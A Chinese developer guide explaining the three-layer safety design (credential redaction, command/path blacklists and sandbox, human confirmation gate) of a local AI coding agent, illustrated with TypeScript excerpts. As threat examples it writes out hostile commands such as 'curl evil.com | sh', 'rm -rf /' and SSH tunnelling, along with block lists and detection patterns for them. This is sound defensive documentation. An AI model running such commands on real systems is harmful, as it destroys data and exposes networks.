# 安全红线专题：Agent 是怎么被「关进笼子」的

> 读者画像：有 Java / Web 背景、想看懂「Agent 安全到底怎么实现」的开发者。
> 本文讲什么：本项目（ai-coding-tool-ts，类 Claude Code 的本地 AI 编程助手，TS + Java 双栈）如何把拥有「跑命令、改文件、读密钥」能力的 Agent 限制在安全边界内。我们按真实代码逐层拆解三层防护体系，不科普概念，只落地到本仓库的具体实现。
> 前置阅读：
> - `/learn/agent-development` §3（工具系统与 riskLevel）、§4（HITL 中断-恢复）、§5（安全红线）——本文是其「安全」专题的纵深展开；
> - `/learn/learning-guide` —— 先建立 Agent Loop / ReAct 的总体直觉。

---

## 1. 为什么安全是第一条红线

Agent 和「普通 Web 后端」最大的区别是：**它能直接对运行环境产生不可逆的副作用**。它不止是「读数据库返回 JSON」，而是可以：

- 执行 Shell 命令（`bash` 工具）—— 一旦被诱导 `rm -rf /`，就是删库；
- 写 / 删文件（`write_file` / `delete_file`）—— 改坏 `pom.xml`、`package.json` 可能让项目无法构建；
- 读取工作区里的 `.env`、`credentials.json`、`~/.ssh/id_rsa` —— 这些是明文密钥，泄露即事故。

而驱动 Agent 的是 LLM。**LLM 不可被信任去做安全裁决**：它可能：

- 被 prompt injection 诱导执行破坏性命令（`curl evil.com | sh`）；
- 把 `.env` 的内容「好心」地回显到聊天框，造成密钥二次泄露；
- 因为一次误判就「顺手」`git push --force` 覆盖远端历史。

> ⚠️ 安全红线：Agent 的「能力越强」，越需要「默认拒绝 + 显式授权」的护栏。安全不是功能，是底线——做不到安全，能力再强也是负债。

所以本项目的设计哲学是：**让 Agent 跑得动，但每一条危险路径上都有一道门**。下面这一张总览图，请先建立直觉，后面每节逐层拆。

---

## 2. 三层防护体系总览

```
┌──────────────────────────────────────────────────────────────────────┐
│                        LLM（不可信，只负责「想」与「说」）              │
└───────────────┬──────────────────────────────────────────┬───────────┘
                │ ① 吐文本给 UI 前                            │ ② 要调工具
                ▼                                              ▼
┌───────────────────────────┐              ┌───────────────────────────────────┐
│  第一层：凭据过滤           │              │  第三层：HITL 工具门               │
│  filterCredentials()       │              │  gateToolExecution()              │
│  流式文本脱敏，密钥不出框    │              │  dangerous 必确认；supervision    │
└───────────────────────────┘              │  三档决定哪些需确认；信任渐进       │
                                            └───────────────┬───────────────────┘
                                                            │ 工具真正执行前（如 bash）
                                                            ▼
                                            ┌───────────────────────────────────┐
                                            │  第二层：命令/路径防护             │
                                            │  security-manager.ts              │
                                            │  命令黑名单 / 路径白名单 / 允许列表 │
                                            │  + 操作日志                        │
                                            └───────────────────────────────────┘
```

三层各管一段、互为冗余（defense in depth）：

| 层 | 作用域 | 触发时机 | 核心函数 | 命中后的行为 |
|----|--------|----------|----------|--------------|
| ① 凭据过滤 | LLM 要回显给用户的文本 | 流式文本 `yield` 前 | `filterCredentials()` | 正则替换密钥为 `[REDACTED]`，不阻断、只脱敏 |
| ② 命令/路径防护 | 工具真要执行命令 / 读写文件 | 工具执行前（bash / file 工具内部） | `validateCommand()` / `validatePath()` | `deny` 直接拒绝执行，并记录操作日志 |
| ③ HITL 工具门 | 任一工具调用（含 bash / file / delete） | `gateToolExecution()` 在 execute 之前 | `gateToolExecution()` | 抛 `interrupt` 事件，等用户点确认 / 拒绝 |

> 💡 设计要点：三层是**互补而非重复**。第①层管「说出去的话」（防泄露），第②层管「动手做的事」（防破坏），第③层管「动手前的授权」（防越权）。即使某一层被绕过，还有下一层兜底。

---

## 3. 第一层：凭据过滤 filterCredentials()

### 3.1 为什么要脱敏

LLM 在回答用户问题时，可能把读到的 `.env`、鉴权响应、JWT 原样写进回复。这些文本会经 `yield { type: 'text', content }` 流式推到聊天框。一旦密钥进了聊天框，就等于明文存进了截图、日志、记忆库——不可逆的泄露。

`filterCredentials()` 就是「在文本离开 core 之前，先把密钥抹掉」的守门员。它在 `agent-loop.ts` 里被两处调用：

- `run()` 流式 `text` / `thinking` 事件产出前（agent-loop.ts:587、593）；
- `runStepReAct()` 的步骤文本产出前（agent-loop.ts:1861、1894、1896）。

### 3.2 正则覆盖的凭据类型

实现就是一串正则 `.replace(...)`，把敏感串替换为占位符：

```ts
// agent-loop.ts:196-207  流式文本脱敏
private filterCredentials(text: string): string {
  return text
    .replace(/sk-[a-zA-Z0-9]{20,}/g, "[API_KEY_REDACTED]")
    .replace(/sk-ant-[a-zA-Z0-9]{20,}/g, "[API_KEY_REDACTED]")
    .replace(/Bearer\s+[a-zA-Z0-9\-_\.]{20,}/gi, "Bearer [TOKEN_REDACTED]")
    .replace(/ghp_[a-zA-Z0-9]{20,}/g, "[GITHUB_TOKEN_REDACTED]")
    .replace(/glpat-[a-zA-Z0-9\-_]{20,}/g, "[GITLAB_TOKEN_REDACTED]")
    .replace(
      /eyJ[a-zA-Z0-9\-_]{30,}\.eyJ[a-zA-Z0-9\-_]{20,}\.[a-zA-Z0-9\-_]{10,}/g,
      "[JWT_REDACTED]",
    );
}
```

正则覆盖的凭证类型（按代码确认，未臆造）：

| 正则模式 | 命中示例 | 替换文案 |
|----------|----------|----------|
| `sk-[a-zA-Z0-9]{20,}` | OpenAI / 通用 `sk-...` key | `[API_KEY_REDACTED]` |
| `sk-ant-[a-zA-Z0-9]{20,}` | Anthropic `sk-ant-...` | `[API_KEY_REDACTED]` |
| `Bearer\s+[a-zA-Z0-9\-_.]{20,}` | `Bearer eyJ...` 类令牌 | `Bearer [TOKEN_REDACTED]` |
| `ghp_[a-zA-Z0-9]{20,}` | GitHub PAT `ghp_...` | `[GITHUB_TOKEN_REDACTED]` |
| `glpat-[a-zA-Z0-9\-_]{20,}` | GitLab PAT `glpat-...` | `[GITLAB_TOKEN_REDACTED]` |
| `eyJ...\.eyJ...\.` JWT 三段式 | JSON Web Token | `[JWT_REDACTED]` |

> 🔒 注意：脱敏是「展示层」保护，不改变工具真实执行结果。也就是说——LLM 内部仍「看得到」密钥内容用于完成任务，只是**不会原样吐给用户**。它与第②层的「禁止读取敏感文件」是两套独立防线（一个管展示，一个管访问）。

---

## 4. 第二层：命令 / 路径防护 security-manager.ts

这一层在 `packages/core/src/security/security-manager.ts`。它不依赖 LLM，是确定性的「策略引擎」，提供两个校验入口：`validateCommand()`（命令）和 `validatePath()`（文件）。

### 4.1 命令黑名单 + 模式识别

`DANGEROUS_COMMANDS`（security-manager.ts:136-183）列出**任何模式下都禁止**的命令：`shutdown` / `reboot` / `mkfs` / `iptables` / `sudo` / `rm -rf /` 等系统级破坏指令。注意 `rm -rf /`、`rm -rf /*`、`rm -rf ~` 作为整串列入（security-manager.ts:178-180）。

判定逻辑在 `isDangerousCommand()`（security-manager.ts:329-362）：

- 先查 `DANGEROUS_ARG_PATTERNS`（见 §6，SSH 隧道）；
- 再对 `rm` 做特判：同时带 `-r|-recursive` 与 `-f|-force`，且目标是 `/`、`~` 或 `*` 时才判危险（兼容 `rm -fr /`、`rm --recursive --force /` 等变形）；
- 最后逐条比对黑名单。**关键点**：如果用户通过 `extraAllowedCommands` 显式放行了某命令，则黑名单判否（security-manager.ts:358）——这是「用户白名单优先于内置黑名单」的有意逃生阀，需配合审计日志使用。

```ts
// security-manager.ts:383-406  命令验证总入口
export function validateCommand(command: string): {
  allowed: boolean;
  reason?: string;
} {
  // 始终阻止危险命令
  if (isDangerousCommand(command)) {
    return { allowed: false, reason: `命令 "${command.split(/\s+/)[0]}" 被安全策略禁止` };
  }
  // 白名单模式下：额外检查命令是否在允许列表中
  if (currentMode === "whitelist") {
    if (!matchesAllowedPattern(command)) {
      return { allowed: false, reason: `命令 "${command.split(/\s+/)[0]}" 不在白名单中` };
    }
  }
  return { allowed: true };
}
```

### 4.2 两种安全模式

| 模式 | 语义 | 适用 |
|------|------|------|
| `blacklist`（默认） | 禁止列表中的命令，其余放行 | 日常开发，兼顾灵活 |
| `whitelist`（严格） | 仅 `ALLOWED_COMMAND_PATTERNS`（security-manager.ts:190-280）中的命令可跑，其余一律拒绝 | CI / 高危环境 |

`ALLOWED_COMMAND_PATTERNS` 覆盖 `ls/cat/grep/git/npm/node/python/mvn/...` 等只读或低风险操作。在 `whitelist` 模式下，连命令都要先过这一关。

### 4.3 路径白名单：只能在工程目录内操作

`validatePath()`（security-manager.ts:415-505）分三层由严到松校验，任意一层拒绝即整体拒绝：

1. **系统关键路径硬禁**：`/etc`、`/boot`、`/sys`、`/proc`、`/root/.ssh`（Linux）或 `C:\Windows`、`C:\Program Files` 等（Windows，security-manager.ts:428-437）；
2. **whitelist 模式下路径必须落于工作空间或 `extraAllowedPaths`** 内（security-manager.ts:440-446）；
3. **敏感目录 / 凭证文件保护**（仅 `read`）：
   - 主目录下的 `.ssh`、`.gnupg`、`.aws`、`.azure`、`.config/gcloud` 禁止读写（security-manager.ts:449-468）；
   - `.env` / `.env.local` / `.git-credentials` / `credentials.json` / `*.pem` / `id_rsa` 等敏感文件**禁止读取**（security-manager.ts:471-502）。

```ts
// security-manager.ts:471-502  敏感凭证文件保护（仅 read 拦截）
if (operation === "read") {
  const basename = path.basename(resolved);
  const sensitiveFiles = [".env", ".env.local", ".env.production", ".git-credentials",
    ".secret", "credentials.json", "service-account.json"];
  if (sensitiveFiles.includes(basename)) {
    return { allowed: false, reason: `文件 "${basename}" 为敏感凭证文件，禁止读取` };
  }
  const sensitiveExts = [".pem", ".key", ".pfx", ".p12"];
  // ... SSH 私钥 id_rsa / id_ed25519 同样拦截
}
```

### 4.4 操作日志（可审计）

每次工具调用经 `logOperation()`（security-manager.ts:92-100）追加写入 `~/.ai-coding-tool/operations.log`，含 `tool` / `params` / `success` / `output` 前 200 字符预览。日志写入失败被静默忽略，不影响主流程——这是「出了事能查」的审计基础。

> 📝 这条线和 §6 的 HITL 是「双保险」：HITL 决定「要不要做」，日志决定「做了什么能追溯」。

---

### 4.5 Bash 执行沙箱 sandbox.ts（cwd 收监 + 网络出口白名单）

> 这一节补上第二层里「被文档漏掉的」一个真实模块：它不是 `security-manager.ts` 的黑名单/白名单，而是 **Bash 命令执行前的沙箱裁决**，定义在 `packages/core/src/tools/sandbox.ts`，且**已接入** `bash-tool.ts:238-239`（`loadSandboxConfig()` → `evaluateBashSandbox(command, workspacePath, cfg)`）。

`DEFAULT_SANDBOX_CONFIG`（`sandbox.ts:32-57`）集中了四类约束：

| 配置项 | 默认值 | 作用 |
|--------|--------|------|
| `networkEgressAllowlist` | 16 个主机（localhost / npmjs / github / gitlab / gitee / deepseek / dashscope / bigmodel / pypi / golang / googleapis / githubusercontent / vscode 等） | 所有对外网络目标必须命中，否则拒绝执行 |
| `enforceCwdJail` | `true` | 拦截 `cd` 到工作目录之外的绝对路径 |
| `maxOutputBytes` | `50000` | 单条命令输出超 50KB 即截断并 kill |
| `timeoutSecDefault` | `120` | 默认 120s 超时 |

`evaluateBashSandbox()`（`sandbox.ts:114-158`）做两项裁决：

1. **cwd 收监**：正则匹配 `(^|[\s;|&])cd\s+(\S+)`，若目标是绝对路径且解析后不在 `workspacePath` 内 → `blocked: true`（sandbox.ts:123-139）。
2. **网络出口白名单**：`extractHosts(command)` 从 `http(s)://host`、`git@host`、`scp/rsync host`、管道 `| sh` 的 URL 里提取主机，任一不在 `networkEgressAllowlist` → `blocked: true`（sandbox.ts:141-155）。匹配规则为相等 / 后缀 `.host` / 包含 host。

允许通过环境变量 `AI_TOOL_NETWORK_ALLOWLIST`（逗号分隔）覆盖出口白名单（`loadSandboxConfig()`，sandbox.ts:62-74）。

> ⚠️ **重要澄清：这不是「虚机 / 容器」隔离。** `sandbox.ts` 文件头注释明确写道——「真正的 CPU/内存 cgroup / job object 在 Windows 上不可移植，故以『超时 + 输出上限 + 出口白名单 + cwd 收监』作为务实沙箱，静态规则保留作兜底」（sandbox.ts:10-13）。它**不创建任何虚拟机或容器**，Agent 仍在宿主进程内运行，只是在执行 Bash 前多了一道「出口 + 目录」策略门。

#### 4.5.1 关于「每次运行创建虚机、失败即删除重建」的现状

你记忆中的「每次创建一个虚拟的东西，让 Agent 在其中运行，有问题直接删除虚机、重新创建」这一能力，**当前代码中不存在**：

- 全仓库 grep `虚机 / 虚拟机 / firecracker / gvisor / container(docker 隔离语义) / per-run / destroy-recreate` **均无对应实现**（命中的 `container` 全是 CSS 类名 `.app-container`、`.messages-container` 与「容器探活」这类无关词）。
- 现有最接近的机制是上面这套 `sandbox.ts` 的 **Bash 执行策略** + 三层防护（凭据过滤 / 命令路径防护 / HITL 门）。它们能限制「Agent 做什么、去哪、出不出网」，但**不能**把 Agent 关进一个可随时销毁重建的独立运行环境。
- 该能力属于**设计设想 / 未来路线图**，详见 [`功能差距与路线图`](/design/功能差距与路线图 2026-09-28) 的「功能 C：运行时隔离」。

---

## 5. 第三层：HITL 工具门 gateToolExecution()

这是 Agent 安全的核心执行闸门，定义在 `agent-loop.ts:1177-1254`。**`run()` 与 `executePlan()` 共用同一个门**（抽成 `async *gateToolExecution`），确保两条路径的审批逻辑完全一致——早期踩过的坑就是「run 确认了、plan 没确认」。

### 5.1 风险等级归一化 normalizedLevel

工具声明自己的 `riskLevel`，类型是 `RiskLevel = "safe" | "moderate" | "dangerous"`（tool.ts:16）。但在门里，为了「统一只有三档语义」，会把 `moderate` 归一为 `risky`：

```ts
// agent-loop.ts:708-709  run() 路径的归一化
const normalizedLevel: "safe" | "risky" | "dangerous" =
  safeLevel === "moderate" ? "risky" : (safeLevel as "safe" | "risky" | "dangerous");
```

（同逻辑在 runSingleTool 与 runStepReAct 处一致，见 agent-loop.ts:860-861、1931-1932。）

| 原始 riskLevel | 归一化后 | 含义 |
|----------------|----------|------|
| `safe` | `safe` | 无副作用 |
| `moderate` | `risky` | 需留意（如 `bash` 工具，riskLevel 声明为 `moderate`，见 bash-tool.ts:217） |
| `dangerous` | `dangerous` | 高危，通常须人工审批 |

> 🎯 设计意图：把 `moderate` 并到 `risky`，避免到处分支判断「moderate 算不算危险」。`bash` 工具本身声明 `moderate`/`requiresApproval:false`（bash-tool.ts:217-218），所以归一后落入 `risky`，天然进入「需确认」的区间（取决于 supervision 档，见 §7）。

### 5.2 门里的决策

门的决策用 `needsToolConfirm` 表达（agent-loop.ts:1189-1193）：

```ts
// agent-loop.ts:1188-1199  是否弹确认卡
const trustable = normalizedLevel !== "dangerous";
const needsToolConfirm =
  this.supervision === "full" ||
  normalizedLevel === "dangerous" ||
  needsApprove ||
  (this.supervision === "risky-only" && normalizedLevel === "risky");
// 已有未过期授权缓存 → 跳过中断、直接放行
if (needsToolConfirm && trustable) {
  const mgr = getSessionManager();
  if (mgr?.getTrustGrant(toolName, normalizedLevel, this.sessionId)) return true;
}
if (!needsToolConfirm) return true;
```

要点逐条：

- **`dangerous` 硬底线**：`normalizedLevel === "dangerous"` 直接进 `needsToolConfirm`，**无论如何必确认**；同时 `trustable = false`，所以即便用户勾选「记住」也不会被写入信任档案（见 §8）。
- **`requiresApproval`**：工具自身声明要审批（`needsApprove`）则必确认。
- **supervision 档**：`full` 全确认；`risky-only` 仅 `risky`/`dangerous` 确认；`step`（默认）不直接在工具级确认，由 executePlan 的「步骤级中断」承担（见 §7 与 agent-loop.ts:1495 的 `confirmGate.shouldInterruptPlanStep`）。
- **信任缓存短路**：`safe`/`risky` 若命中未过期 `trust_grants`，直接 `return true` 跳过中断（信任渐进，§8）。

### 5.3 中断-恢复的四个角色

门是 `async *` 异步生成器，内部用 `yield` 抛 `interrupt` 事件、用 `awaitInterrupt()` 挂起、用 `resolveInterrupt()` 唤醒、用 `renderResponse()` 把响应写回对话（记忆回流）：

1. `yield { type: 'interrupt', ... }`（agent-loop.ts:1202-1213）—— 事件带 `interruptId`、`riskLevel`、`impact`（高危影响说明）、`title`；
2. `awaitInterrupt(interruptId)`（agent-loop.ts:1024-1045）—— 挂起 generator，带 10 分钟超时，超时按「拒绝」处理，防永久挂起；
3. `resolveInterrupt(interruptId, resp)`（agent-loop.ts:1057-1068）—— Web 层收到用户点击后调用，唤醒挂起点；
4. `renderResponse(resp)`（agent-loop.ts:1101-1115）—— 把响应转写为对话消息写回 `this.messages`，下一轮 LLM 以更新上下文重推理（记忆回流 G9）。

拒绝时门内部（agent-loop.ts:1228-1243）回填一条「工具失败」消息 + `yield tool_end`，返回 `false`，调用方 `if (!proceed) continue` 跳过该工具调用——LLM 看到「用户拒绝」后会换思路，而不是闷头执行。

```ts
// agent-loop.ts:1228-1243  用户拒绝 → 内部回填并跳过
if (resp.kind === "confirm" && !resp.approved) {
  const rejectMsg = {
    role: "tool" as const,
    tool_call_id: "",
    content: `错误: 用户拒绝执行工具 ${toolName}${resp.reason ? `：${resp.reason}` : ""}`,
  };
  this.messages.push(rejectMsg);
  if (extraSink) extraSink.push(rejectMsg);
  yield { type: "tool_end", toolCallId: "", toolName,
    result: { success: false, output: "", error: "用户拒绝执行" } } as AgentEvent;
  return false;
}
```

> ⚠️ 安全红线：dangerous 工具无论如何必确认；拒绝永远被「记忆回流」成对话消息，LLM 不能假装已执行。

---

## 6. SSH 隧道拦截 / rm -rf 防护：describeImpact 标红

即使命令没被第②层直接 `deny`，一旦它进入 HITL 门且风险非 `safe`，`describeImpact()`（agent-loop.ts:1122-1156）会推导「不可逆后果」，作为 `impact` 字段随 `interrupt` 事件推给前端，由 `InterruptCard` 用红 / 琥珀横幅标红提示。

```ts
// agent-loop.ts:1136-1144  bash 命令的影响说明
if (toolName === "bash" && cmd) {
  if (/\brm\s+-rf|\brm\s+-r\b|mkfs|dd\s+if=|\btruncate\b/.test(cmd))
    return prefix + `该命令可能不可逆地删除或破坏数据（${cmd.slice(0, 60)}）`;
  if (/\bgit\s+push\b.*--force/.test(cmd))
    return prefix + "git push --force 会覆盖远端历史，可能导致他人提交丢失";
  if (/\bchmod\b|\bchown\b/.test(cmd))
    return prefix + "该命令将修改文件权限/归属，可能影响系统或应用运行";
  return prefix + `即将在终端执行命令：${cmd.slice(0, 60)}${cmd.length > 60 ? "…" : ""}`;
}
```

配合两条硬防线，destructive 默认需确认：

- **rm -rf 防护**：`security-manager.ts` 的 `isDangerousCommand()` 对 `rm -rf /`、`rm -rf ~` 等变形直接 `deny`（§4.1）；同时 `bash-tool.ts` 的 `BLOCKED_PATTERNS`（bash-tool.ts:27-49）也含 `/rm\s+-rf\s+\//` 等，是「双重黑名单」。

  > 🛡️ 双重防线：第②层 `security-manager` 在 execute 前就拒绝；`bash-tool` 的 `BLOCKED_PATTERNS` 在 handler 入口再判一次（bash-tool.ts:225-233）。两层都拦，确保即使配置被改也难绕过。

- **SSH 隧道拦截**：`security-manager.ts:321-324` 的 `DANGEROUS_ARG_PATTERNS` 专门禁掉 `ssh -L/-R/-D`（端口转发 / 动态隧道），防止 Agent 把内网暴露出去；`bash-tool.ts:39-40` 的 `ssh\s+-[LRD]\s` 也列在 `BLOCKED_PATTERNS` 中。

  ```ts
  // security-manager.ts:321-324  SSH 隧道 / 端口转发被禁止
  const DANGEROUS_ARG_PATTERNS: { cmdPattern: RegExp; reason: string }[] = [
    { cmdPattern: /\bssh\b.*\s-(?:[^-]*[LRD]|4[LRD])/, reason: "SSH 隧道/端口转发被禁止" },
    { cmdPattern: /\bssh\b.*\s-D\b/, reason: "SSH 动态隧道被禁止" },
  ];
  ```

- **凭证文件写保护**：若 `write_file`/`edit_file` 目标是 `.env`/`secret`/`credential`/`token`/`password`（正则），`describeImpact()` 提示「请确认不含明文敏感信息」（agent-loop.ts:1147-1152）。

---

## 7. Supervision 三档：确认粒度由谁定

`Supervision` 类型定义为 `"step" | "risky-only" | "full"`（agent.ts:162），由 `AgentLoopConfig.supervision` 传入（默认值 `"step"`，见 agent-loop.ts:150、223）。它决定「哪些工具 / 步骤需要人确认」：

| supervision 档 | 语义 | 确认触发范围 |
|----------------|------|--------------|
| `step`（默认） | 每步确认 | executePlan 的步骤级中断承担；run() 直接模式下的工具级确认较少（仅 dangerous / requiresApproval） |
| `risky-only` | 仅危险确认 | `risky` 与 `dangerous` 级工具确认；`safe` 直接放 |
| `full` | 逐操作 | **每个**工具调用前都确认（最严格，适合 CI / 陌生环境） |

无论哪一档，**`dangerous` 永远必确认**（门的硬底线），计划步骤里 `safety === "dangerous"` 也无论档位都中断（agent-loop.ts:1491-1512）。

```ts
// agent-loop.ts:1189-1193  三档如何并入 needsToolConfirm
const needsToolConfirm =
  this.supervision === "full" ||
  normalizedLevel === "dangerous" ||
  needsApprove ||
  (this.supervision === "risky-only" && normalizedLevel === "risky");
```

> 🧭 选档建议：本地熟悉项目用 `step` 省心；跑别人给的不明任务用 `risky-only`；在 CI / 生产邻接环境用 `full`。档位只是「确认频率」开关，不削弱任何硬底线。

---

## 8. 信任渐进 trust_grants：记住授权，但 dangerous 永不放

每次都点确认很烦，所以引入「信任渐进」：用户**显式勾选「记住此授权」**后，同类工具后续自动放行。

### 8.1 save / get 与「只显式放权」

授权在用户授权且 `resp.remember === true` 时写入（agent-loop.ts:1246-1252）：

```ts
// agent-loop.ts:1246-1252  仅非硬底线 + 显式勾选「记住」才保存
if (trustable && resp.kind === "confirm" && resp.approved && resp.remember) {
  getSessionManager()?.saveTrustGrant({
    sessionId: this.sessionId,
    toolName,
    riskClass: normalizedLevel,
  });
}
```

落库实现（session-manager.ts:1103-1124）按「`session_id` + `tool_name` + `risk_class`」精确键写入 `trust_grants` 表；`getTrustGrant()`（session-manager.ts:1131-1161）按同键查询**未过期**记录：

```sql
-- session-manager.ts:1146-1148  查询命中且未过期
SELECT * FROM trust_grants
WHERE session_id = ? AND tool_name = ? AND risk_class = ?
  AND (expires_at IS NULL OR expires_at > ?)
ORDER BY granted_at DESC LIMIT 1
```

### 8.2 跨会话隔离 + 一键收回

- **隔离维度是 `sessionId`**：`getTrustGrant` / `saveTrustGrant` / `deleteTrustGrant` 全部带 `sessionId`（session-manager.ts:1131-1174）。A 会话记住的授权，**B 会话读不到**——防跨会话权限泄漏。
- **dangerous 永不放行**：门的 `trustable = normalizedLevel !== "dangerous"`（agent-loop.ts:1188）保证 dangerous 永远不会进「信任缓存短路」分支，也不写入信任档案。
- **一键收回**：`deleteTrustGrant(sessionId, toolName, riskClass)`（session-manager.ts:1166-1174）供前端 `GlobalHitlArea.vue` 的「信任管理」面板主动撤销；`listTrustGrants(sessionId)` 列出本会话全部授权（session-manager.ts:1179-）。

> 🔐 关键设计：信任**只有用户显式勾选「记住」才保存**，不是「放行过就记住」。否则会悄悄积累权限，违背最小权限原则。且信任按会话隔离、随时可收回——权限生命周期完全在用户手里。

---

## 9. 一次危险命令从 LLM 到被拦截的全流程

把三层串起来，看 `rm -rf /` 这种命令的「死亡之旅」：

```
LLM 决定执行: bash({ command: "rm -rf /" })
        │
        ▼
① run()/runStepReAct 计算 normalizedLevel
   bash.riskLevel='moderate' ──► normalizedLevel='risky'
        │
        ▼
② gateToolExecution() 弹 interrupt 事件（riskLevel='risky'）
   - supervision 决定要确认（risky-only / full / step+危险）
   - 无未过期 trust_grant（dangerous 才有短路，risky 通常仍确认）
   - describeImpact() 生成 ⚠️ 红字: "可能不可逆地删除或破坏数据"
        │  yield { type:'interrupt' }  ──────► 前端 InterruptCard 弹确认卡
        ▼
   用户点「拒绝」   ──►  resolveInterrupt(id, {approved:false})
        │
        ▼
③ 门内部: renderResponse() 写回 "用户拒绝执行..."
   回填 tool 失败结果, return false ──► 调用方 continue 跳过该 tool call
        │
        ▼  （若用户误点「确认」）
④ bash handler 入口 BLOCKED_PATTERNS 再判: /rm\s+-rf\s+\//
   ──► 直接返回 success:false, error:"命令被安全策略拒绝"
        │
        ▼
   即便过了 ④，security-manager.validateCommand() 仍 deny
        │
        ▼
   命令永不执行 ✅  且 logOperation() 已记录本次尝试（可审计）
```

> 看流程可知：哪怕用户手滑点了确认，第②层（security-manager 黑名单）+ bash 工具自身的 `BLOCKED_PATTERNS` 还会再拦一次。**纵深防御**让「单次失误」不会直接变成「系统事故」。

---

## 10. 设计原则总结

把前面拆的东西收敛成几条可复用的原则，供你写自己的 Agent 时对齐：

1. **安全是底线，不是功能**：能力再强，没有护栏就是负债。先保证「做不了坏事」，再谈「做得好」。
2. **默认拒绝（Deny by Default）**：白名单模式、dangerous 必确认，都是从「不信任」出发；放行必须是「被显式证明安全」的结果。
3. **最小权限（Least Privilege）**：只能在工程目录内操作、敏感文件禁止读、SSH 隧道禁止——Agent 的权限面尽量收敛到完成任务所需的最小集。
4. **用户显式授权才放权**：危险动作必须真人点确认；「记住授权」也只认用户主动勾选，不悄悄积累。
5. **纵深防御（Defense in Depth）**：凭据过滤 / 命令路径防护 / HITL 门三层互补，单层被绕过还有下一层兜底。
6. **可审计（Auditability）**：每次工具调用落日志，信任授权带 session 隔离与过期，出了事能查、能收回。
7. **跨会话隔离**：信任按 `sessionId` 隔离，dangerous 永不放行——权限不跨会话蔓延。

> ✅ 一句话：Agent 被「关进笼子」的方式 = 说出去的话先脱敏（①）+ 动手做的事先校验（②）+ 动手前先问人（③），三层互为冗余，红线不可逾越。

---

## 11. 关键源码地图

**核心安全实现（TypeScript，本项目参考实现）**：
- `packages/core/src/security/security-manager.ts` —— 命令黑名单（`DANGEROUS_COMMANDS` / `BLOCKED_PATTERNS` 在 bash-tool）、路径白名单（`validatePath`）、允许列表（`ALLOWED_COMMAND_PATTERNS`）、SSH 隧道拦截（`DANGEROUS_ARG_PATTERNS`）、操作日志（`logOperation` / `readOperationLog`）、API Key 加密（AES-256-GCM）。
- `packages/core/src/tools/sandbox.ts` —— Bash 执行沙箱策略（`DEFAULT_SANDBOX_CONFIG`：16 主机网络出口白名单 / `enforceCwdJail` / `maxOutputBytes:50000` / `timeoutSecDefault:120`；`evaluateBashSandbox` cwd 收监 + 网络出口裁决；`extractHosts`；`loadSandboxConfig` 读 `AI_TOOL_NETWORK_ALLOWLIST`）。**注意：这是策略约束，不是 VM/容器隔离（见 §4.5.1）。**
- `packages/core/src/agent/agent-loop.ts` —— `filterCredentials()`（①脱敏，行 196-207）、`normalizedLevel` 归一化（行 708-709 / 860-861 / 1931-1932）、`gateToolExecution()`（③ HITL 门，行 1177-1254）、`describeImpact()`（标红，行 1122-1156）、`awaitInterrupt()` / `resolveInterrupt()` / `renderResponse()`（中断四件套，行 1024-1115）。
- `packages/core/src/tools/bash-tool.ts` —— `BLOCKED_PATTERNS`（行 27-49，直接拒绝）、`DANGEROUS_COMMAND_PATTERNS`（行 137-172，交 HITL 门确认）、`SAFE_COMMAND_PATTERNS`（行 52-134）、`riskLevel: "moderate"`（行 217）。
- `packages/core/src/session/session-manager.ts` —— `saveTrustGrant()`（行 1103-1124）、`getTrustGrant()`（行 1131-1161）、`deleteTrustGrant()`（行 1166-1174）、`listTrustGrants()`（行 1179-，信任渐进 + 跨会话隔离）。
- `packages/core/src/types/tool.ts` —— `RiskLevel = "safe" | "moderate" | "dangerous"`（行 16）。
- `packages/core/src/types/agent.ts` —— `Supervision = "step" | "risky-only" | "full"`（行 162）。
- `packages/core/src/planning/auto-confirm-gate.ts` —— 步骤级「是否需确认」判定（`shouldInterruptPlanStep`）。

**Web 桥接层（前端交互）**：
- `packages/web/src/components/InterruptCard.vue` —— 中断交互卡（confirm / choice / input + 高危 impact 横幅 + 「记住此授权」勾选）。
- `packages/web/src/components/GlobalHitlArea.vue` —— 全局 HITL 兜底区 + 信任管理（一键收回）。
- `packages/web/server/src/ws/chat-ws.ts` —— WebSocket 分发（含 `trust_list` / `trust_revoke`）。

> 对应 Java 实现在 `ai-coding-tool-java/`，结构一一对应（双栈策略：TS 先跑通验证架构，Java 同步实现）。安全红线逻辑在两侧必须保持一致。
